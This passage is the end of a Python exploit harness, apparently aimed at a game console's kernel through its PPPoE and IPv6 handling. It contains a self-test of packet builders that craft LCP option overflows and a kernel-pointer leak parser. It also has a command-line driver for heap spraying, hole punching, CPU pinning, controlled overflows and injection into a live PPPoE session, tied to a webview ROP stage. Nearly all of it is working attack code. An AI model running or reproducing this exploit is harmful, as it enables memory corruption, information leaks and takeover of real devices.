                  "    30-zone object (defrouter/in6m) not an ip6opt buffer -> spray MORE\n"
                  "    ip6opt buffers from the webview to dominate the zone, then retry.")

# ---------- offline self-test ----------
def selftest():
    ok = True

    def check(name, cond):
        nonlocal ok
        ok = ok and cond
        print("  [%s] %s" % ("PASS" if cond else "FAIL", name))

    s6 = ip6("fe80::1234:41ff:9f9f:41ff")
    d6 = ip6("fe80::1")

    # 1. internet checksum sanity: sum of a packet incl. its own checksum == 0
    e = echo_req(s6, d6)
    check("echo-req icmp6 checksum self-consistent",
          icmp6_cksum(s6, d6, e) == 0)
    na = neigh_adv(s6, d6, s6, b"\x11\x22\x33\x44\x55\x66")
    check("neigh-adv checksum self-consistent", icmp6_cksum(s6, d6, na) == 0)
    ns = neigh_sol(s6, d6, s6, b"\x11\x22\x33\x44\x55\x66")
    check("neigh-sol checksum self-consistent", icmp6_cksum(s6, d6, ns) == 0)

    # 2. IPv6 header fields + length
    pkt = ipv6(s6, d6, na)
    check("ipv6 version nibble == 6", (pkt[0] >> 4) == 6)
    check("ipv6 payload-len field matches", struct.unpack("!H", pkt[4:6])[0] == len(na))
    check("ipv6 next-header == ICMPv6", pkt[6] == IPPROTO_ICMPV6)
    check("ipv6 total length == 40 + body", len(pkt) == 40 + len(na))

    # 3. parse round-trips
    m = parse_icmp6(pkt)
    check("parse_icmp6 type == NA", m and m["type"] == ND_NA)
    check("parse_icmp6 src preserved", m and m["src"] == s6)
    opts = icmp6_options(m["body"], 20)
    check("NA carries one TgtLLAddr option", len(opts) == 1 and opts[0][0] == NDOPT_TGT_LLADDR)
    check("TgtLLAddr option carries the MAC",
          opts[0][1] == bytes([NDOPT_TGT_LLADDR, 1]) + b"\x11\x22\x33\x44\x55\x66")

    # 4. nd option format: len byte is in 8-byte units
    o = nd_opt(NDOPT_SRC_LLADDR, b"\xaa" * 6)
    check("nd_opt is 8 bytes, len=1", len(o) == 8 and o[1] == 1)

    # 5. PPPoE session framing round-trip (uncompressed proto)
    sess = pppoe_sess(SESSION_ID, ppp(PPP_LCP, cp(CONF_ACK, 7, b"\x01\x04\x05\xdc")))
    pr = parse_session(sess)
    check("parse_session recovers LCP proto", pr and pr[0] == PPP_LCP)
    check("parse_session recovers conf-ack code", pr and pr[1][0] == CONF_ACK)

    # 6. overflow option builder: size + fixed content
    opt = build_overflow_options(10)
    check("overflow builder: 10*2 + 4 terminator", len(opt) == 24)
    check("overflow builder: 03 02 repeating", opt[0:4] == b"\x03\x02\x03\x02")
    check("overflow builder: MRU terminator", opt[-4:] == b"\x01\x04\x05\xdc")

    # 7. P0 controlled overflow: ~M lands at victim[0..3] with buf[1] set
    o, v, M = build_controlled_options(0x7f, m_tail=4)
    check("controlled: victim[1] == requested buf1 (0x7f)", v[1] == 0x7f)
    check("controlled: victim[0..3] == ~M", v[:4] == bytes(b ^ 0xff for b in M))
    check("controlled: victim tail is 03 04 c0 23", v[4:8] == b"\x03\x04\xc0\x23")
    check("controlled: magic short option present", b"\x05\x02" + M in o)
    check("controlled: k == m_tail+2 PAP leading", o[:12] == b"\x03\x02" * 6)
    check("confnak sets magic (05 06 M)", build_confnak_magic(M) == b"\x05\x06" + M)
    mm, vv = magic4_for_buf1(0x01)
    check("magic4_for_buf1 round-trips buf1", (bytes(b ^ 0xff for b in mm))[1] == 0x01)

    # 8. r_hdrlen network-side leak parse (ether_output fast-path readback)
    leaked = bytes(range(0xc0 - 14))                       # stand-in; leaked[j] = lle[0x2e+j]
    reply_tail = b"\x60" + b"\x00" * 39 + b"\x81\x00\x00\x00\x00\x00\x00\x01"  # IPv6(40)+echo(8)
    got = find_leak(leaked + reply_tail + LEAK_MARKER)
    check("find_leak detects enlarged r_hdrlen", got is not None and got[0] == 0xc0)
    check("find_leak recovers leaked length", bool(got) and len(got[1]) == 0xc0 - 14)
    check("find_leak maps leaked[j] -> lle[0x2e+j]", bool(got) and got[1] == leaked)
    check("find_leak ignores a normal-length reply", find_leak(reply_tail + LEAK_MARKER) is None)
    probe = bytearray(0xc0 - 14)
    probe[0x50 - 0x2e:0x50 - 0x2e + 8] = struct.pack("<Q", 0xffffffff80abcdef)  # fake .text ptr
    fields = dict((off, (w, tag)) for off, _l, w, tag in leak_fields(bytes(probe)))
    check("leak_fields reads lle+0x50 word", fields.get(0x50, (0,))[0] == 0xffffffff80abcdef)
    check("leak_fields flags a kernel .text ptr", "KERNEL" in fields.get(0x50, (0, ""))[1])

    # 9. phase-shift leak overflow builder + magic capture
    lo = build_leak_overflow(10, b"\xde\xad\xbe\xef")
    check("leak overflow: magic option first (05 06 + M)", lo[:6] == b"\x05\x06\xde\xad\xbe\xef")
    check("leak overflow: PAP pattern after the magic", lo[6:10] == b"\x03\x02\x03\x02")
    check("leak overflow: MRU terminator", lo[-4:] == b"\x01\x04\x05\xdc")
    check("leak overflow: length = 6 + 2n + 4", len(build_leak_overflow(10)) == 6 + 20 + 4)
    check("lcp_magic extracts the type-5 magic",
          lcp_magic(b"\x03\x04\xc0\x23\x05\x06\x11\x22\x33\x44") == b"\x11\x22\x33\x44")
    check("lcp_magic returns None when absent", lcp_magic(b"\x01\x04\x05\xdc") is None)

    print("\n%s" % ("ALL PASS" if ok else "FAILURES PRESENT"))
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", default="eno1")
    ap.add_argument("--target", default="", help="console MAC (optional; learned from PADI)")
    ap.add_argument("--spray", type=int, default=2048, help="in6_llentry spray count")
    ap.add_argument("--hole-start", type=int, default=1024, help="start punching holes at this index")
    ap.add_argument("--hole-space", type=int, default=2, help="punch a hole every Nth entry")
    ap.add_argument("--pin", type=int, default=4000, help="invalid PPPoE frames to pin CPU0")
    ap.add_argument("--corrupt", type=int, default=1, help="overflow conf-reqs to send")
    ap.add_argument("--n", type=int, default=10, help="short auth-proto options (overflow size)")
    ap.add_argument("--optlen", type=int, default=2)
    ap.add_argument("--ident", type=int, default=0x41)
    ap.add_argument("--no-groom", action="store_true", help="skip spray/pin (A/B adjacency baseline)")
    ap.add_argument("--leak-all", action="store_true",
                    help="report every leaking neighbour instead of stopping at the first")
    ap.add_argument("--no-shift", action="store_true",
                    help="plain overflow pattern (panic/sweep); default prepends a magic option "
                         "to phase-shift the pattern so +0x38 gets 0xc0 (the r_hdrlen leak)")
    ap.add_argument("--sweep", default="", help="lo,hi: groom once then fire each n, liveness after each")
    ap.add_argument("--inject", action="store_true",
                    help="inject the controlled overflow into a live pppoe-server session")
    ap.add_argument("--leak-buf1", default="0x7f",
                    help="ip6opt hdrlen to force via the magic nak (OOB read len = buf1*8+8)")
    ap.add_argument("--m-tail", type=int, default=4, help="trailing PAP naks after the magic option")
    ap.add_argument("--verbose", action="store_true")
    ap.add_argument("--wait-udp", type=int, default=0,
                    help="before injecting, block for one UDP packet on this port (the webview's in-ROP signal)")
    ap.add_argument("--selftest", action="store_true", help="offline packet-layer checks, no root")
    a = ap.parse_args()
    if a.selftest:
        return selftest()
    a.sweep = tuple(int(x) for x in a.sweep.split(",")) if a.sweep else None
    a.leak_buf1 = int(a.leak_buf1, 0)
    if a.inject:
        Harness(a).run_inject()
    else:
        Harness(a).run()
    return 0


if __name__ == "__main__":
    sys.exit(main())
